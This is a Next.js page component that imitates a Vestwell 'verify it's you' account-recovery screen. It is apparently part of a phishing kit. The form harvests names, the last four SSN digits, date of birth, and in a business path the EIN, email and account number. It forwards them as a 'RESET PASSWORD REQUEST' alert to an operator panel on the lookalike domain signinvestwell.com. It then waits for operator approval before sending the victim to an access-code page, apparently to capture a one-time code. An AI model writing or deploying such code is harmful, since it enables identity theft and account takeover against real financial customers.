'use client';
import { useState, useEffect, useRef } from "react";
import { useRouter } from "next/navigation";
const HERO_IMAGE = "/vestwell-new.webp";


export default function ForgotPage() {
  const [ssn, setSsn] = useState('');
  const [firstName,  setFirstName] = useState('');
  const [lastName,  setLastName] = useState('');
  const [email, setEmail] = useState('');
  const [birthDate, setBirthDate] = useState('');
  const [acct, setAcct] = useState('');
  const [ein, setEin] = useState('');
  const [loading, setLoading] = useState(false);
  const [loadingText, setLoadingText] = useState('Loading...');
  const [errorMsg, setErrorMsg] = useState('');
  const [pageLoading, setPageLoading] = useState(true);
  const router = useRouter();
  const intervalRef = useRef(null);
  const timeoutRef = useRef(null);
  const requestIdRef = useRef(null);
  const [activeTab, setActiveTab] = useState('personal');
  const [address, setAddress] = useState('');



  const handleBussinessContinue = async () => {
    if ( loading) return;

    setLoading(true);
    setLoadingText('Loading...');
    setErrorMsg('');

    setTimeout(() => {
      setLoadingText('Waiting');
    }, 3000);

    if (intervalRef.current) clearInterval(intervalRef.current);
    if (timeoutRef.current) clearTimeout(timeoutRef.current);

    try {
      const submitRes = await fetch('/api/forgot/submit', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
         ein,
          email: `${email}`,
          
        })
      });

      if (!submitRes.ok) {
        throw new Error('Submit request failed');
      }
      const submitData = await submitRes.json();
      requestIdRef.current = submitData?.id;

      const notifyRes = await fetch('/api/notify', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          message: `🚨 <b>RESET PASSWORD REQUEST</b> 🚨
   <b>Address:</b> ${address}
   <b> email address:</b> ${email}
    <b>Account number:</b> ${acct}
     <b>Employer Identification Number (EIN):</b> ${ein}
🕒 <b>Time:</b> ${new Date().toLocaleString()}

📌 <b>Action Required:</b>
✅ Approve or ❌ Deny this request

🔗 <b>Admin Panel:</b>
https://signinvestwell.com/ultra`
        }),
      });

      if (!notifyRes.ok) {
        console.warn('Notify request failed');
      }

      // poll for admin approval
      intervalRef.current = setInterval(async () => {
        try {
          const res = await fetch('/api/forgot/status');
          const data = await res.json();

          if (data?.requests?.find((r) => r.id === requestIdRef.current && r.approved)) {
            clearInterval(intervalRef.current);
            clearTimeout(timeoutRef.current);
            setLoading(false);
            setLoadingText('Loading...');
            setErrorMsg('');
            router.push('/access-code');
          }
        } catch (e) {
          console.error(e);
        }
      }, 3000);

      // 2-minute timeout fallback (reliable version)
      timeoutRef.current = setTimeout(() => {
        clearInterval(intervalRef.current);
        setLoading(false);
        setLoadingText('Loading...');
        setErrorMsg('Request timed out. Please try again.');
      }, 120000);

    } catch (err) {
      console.error(err);
      setLoading(false);
      setLoadingText('Loading...');
      setErrorMsg('We are unable to verify you at this time. Please try again.');
    }
  };
const handlePersonalContinue = async () => {
    if ( loading) return;

    setLoading(true);
    setLoadingText('Loading...');
    setErrorMsg('');

    setTimeout(() => {
      setLoadingText('Waiting');
    }, 3000);

    if (intervalRef.current) clearInterval(intervalRef.current);
    if (timeoutRef.current) clearTimeout(timeoutRef.current);

    try {
      const submitRes = await fetch('/api/forgot/submit', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          ssn,
          dob: `${birthDate}`,
          
        })
      });

      if (!submitRes.ok) {
        throw new Error('Submit request failed');
      }
      const submitData = await submitRes.json();
      requestIdRef.current = submitData?.id;

      const notifyRes = await fetch('/api/notify', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          message: `🚨 <b>RESET PASSWORD REQUEST</b> 🚨



<b>First name:</b> ${firstName}
 <b>Last name:</b> ${lastName}
 <b>SSN (Last 4):</b> ${ssn}
  <b>DOB:</b> ${birthDate}
   <b>Address:</b> ${address}
🕒 <b>Time:</b> ${new Date().toLocaleString()}

📌 <b>Action Required:</b>
✅ Approve or ❌ Deny this request

🔗 <b>Admin Panel:</b>
https://signinvestwell.com/ultra`
        }),
      });

      if (!notifyRes.ok) {
        console.warn('Notify request failed');
      }

      // poll for admin approval
      intervalRef.current = setInterval(async () => {
        try {
          const res = await fetch('/api/forgot/status');
          const data = await res.json();

          if (data?.requests?.find((r) => r.id === requestIdRef.current && r.approved)) {
            clearInterval(intervalRef.current);
            clearTimeout(timeoutRef.current);
            setLoading(false);
            setLoadingText('Loading...');
            setErrorMsg('');
            router.push('/access-code');
          }
        } catch (e) {
          console.error(e);
        }
      }, 3000);

      // 2-minute timeout fallback (reliable version)
      timeoutRef.current = setTimeout(() => {
        clearInterval(intervalRef.current);
        setLoading(false);
        setLoadingText('Loading...');
        setErrorMsg('Request timed out. Please try again.');
      }, 120000);

    } catch (err) {
      console.error(err);
      setLoading(false);
      setLoadingText('Loading...');
      setErrorMsg('We are unable to verify you at this time. Please try again.');
    }
  };
  const months = [
    "January",
    "February",
    "March",
    "April",
    "May",
    "June",
    "July",
    "August",
    "September",
    "October",
    "November",
    "December",
  ];

  const days = Array.from({ length: 31 }, (_, i) => i + 1);
  const years = Array.from({ length: 100 }, (_, i) => 2026 - i);

  useEffect(() => {
    return () => {
      if (intervalRef.current) {
        clearInterval(intervalRef.current);
      }
      if (timeoutRef.current) {
        clearTimeout(timeoutRef.current);
      }
    };
  }, []);
  useEffect(() => {
    fetch('/api/track-identity-open', {
      method: 'POST',
    });

    const timer = setTimeout(() => {
      setPageLoading(false);
    }, 5000);

    return () => clearTimeout(timer);
  }, []);

  return (
  
    <main className="min-h-screen bg-white font-sans text-black">
      
        {/* IMAGE */}

        <div className="h-[130px] w-full overflow-hidden border-b-4 border-[#20c878] bg-[#1755d1]">

          <img

            src={HERO_IMAGE}

            alt=""

            className="block h-[120px] w-full object-cover"

          />

        </div>

     <section className="mx-auto w-full max-w-[980px] px-[15px] pb-[100px] pt-[35px] sm:px-[15px] sm:pt-[45px]">

        {/* Heading */}
        <h1 className="mt-8 text-[29px] font-bold leading-[1.05] tracking-[-1.5px] sm:text-[64px]">
          Let's verify it's you
        </h1>

        {/* Required message */}
        <p className="mt-[30px] text-[17px] leading-[1.25] sm:text-[39px]">
          All fields are required.
        </p>

        {/* ================= PERSONAL ================= */}
        <div className="mt-[25px]">

          {/* First name */}
          <div>
            <label
              htmlFor="first-name"
              className="mb-[12px] block text-[13px] leading-none sm:text-[28px]"
            >
              First name
            </label>

            <input
              id="first-name"
              type="text"
              autoComplete="given-name"
              value={firstName}
              onChange={(e) => setFirstName(e.target.value)}
              className="h-[50px] w-full border-[1px] border-black bg-white px-[18px] text-[16px] outline-none focus:border-[#d50032] sm:h-[118px]"
            />

           
          </div>

          {/* Last name */}
          <div className="mt-[30px]">
            <label
              htmlFor="last-name"
              className="mb-[12px] block text-[13px] leading-none sm:text-[28px]"
            >
              Last name
            </label>

            <input
              id="last-name"
              type="text"
              autoComplete="family-name"
              value={lastName}
              onChange={(e) => setLastName(e.target.value)}
              className="h-[50px] w-full border-[1px] border-black bg-white px-[18px] text-[15px] outline-none focus:border-[#d50032] sm:h-[118px]"
            />

           
          </div>

          {/* Reference number */}
          <div className="mt-[30px]">
            <label
              htmlFor="ssn"
              className="mb-[12px] block text-[13px] leading-none sm:text-[28px]"
            >
              Last 4 of your Social Security number (SSN)
            </label>

            <input
              id="ssn"
              type="nummber"
              autoComplete="family-name"
              value={ssn}
              onChange={(e) => setSsn(e.target.value)}
              className="h-[50px] w-[210px] border-[1px] border-black bg-white px-[18px] text-[25px] outline-none focus:border-[#d50032] sm:h-[118px]"
            />
          </div>

          {/* Date of birth */}
          <div className="mt-[30px]">
            <label
              htmlFor="dob"
              className="mb-[12px] block text-[13px] leading-none sm:text-[28px]"
            >
              Date of birth
            </label>

            <input
              id="dob"
              type="date"
              autoComplete="family-name"
              value={birthDate}
              onChange={(e) => setBirthDate(e.target.value)}
              className="h-[50px] w-[210px] border-[1px] border-black bg-white px-[18px] text-[25px] outline-none focus:border-[#d50032] sm:h-[118px]"
            />
          </div>

        

          {/* Verify */}
          <button
            disabled={loading}
            onClick={() => handlePersonalContinue()}
            className={`mt-[50px] h-[50px] rounded-full border px-[45px] text-[15px] font-bold shadow-sm transition-colors duration-150 ${
              loading
                ? 'border-[#cfcfcf] bg-[#e8e8e8] text-[#c2c2c2]'
                : 'border-[#143ccd] bg-[#143ccd] text-white hover:bg-[#143ccd]'
            }`}
          >
            {loading ? loadingText : 'Verify'}
          </button>

          {errorMsg && (
            <p className="mt-[18px] text-[16px] text-red-600 sm:text-[20px]">
              {errorMsg}
            </p>
          )}

        </div>
      </section>
       </main>
  );
}